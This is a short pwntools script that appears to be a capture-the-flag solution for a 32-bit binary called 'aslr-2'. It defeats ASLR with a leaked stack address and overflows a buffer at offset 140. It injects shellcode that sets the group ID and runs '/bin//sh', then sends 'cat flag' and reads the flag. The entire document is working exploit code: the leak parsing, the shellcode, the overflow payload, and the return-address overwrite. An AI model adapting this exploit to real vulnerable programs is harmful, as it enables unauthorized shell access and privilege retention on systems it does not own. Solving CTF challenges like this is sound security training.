from pwn import *
import re

context.arch = 'i386'

io = process('./aslr-2')

# Wait for the leak prompt and capture the line containing addresses
io.recvuntil(b'leak some?: ')
leaks_line = io.recvline().decode().strip()
leaks = leaks_line.split(' ')

# Extract the 6th leaked address (index 5) which is a stack pointer
leak_ptr = int(leaks[5], 16)

# Calculate the start of the buffer
buffer_start = leak_ptr - 136

# 32-bit shellcode from the earlier challenges
shellcode_asm = '''
    .att_syntax
    push $50
    pop %eax
    int $0x80

    mov %eax, %ebx
    mov %eax, %ecx
    push $71
    pop %eax
    int $0x80

    xor %edx, %edx
    push %edx
    push $0x68732f2f
    push $0x6e69622f
    mov %esp, %ebx
    xor %ecx, %ecx
    push $11
    pop %eax
    int $0x80
'''
shellcode = asm(shellcode_asm)

offset = 140
payload = shellcode
payload += b"A" * (offset - len(shellcode))
payload += p32(buffer_start)

io.sendlineafter(b'name: ', payload)

sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag.decode())
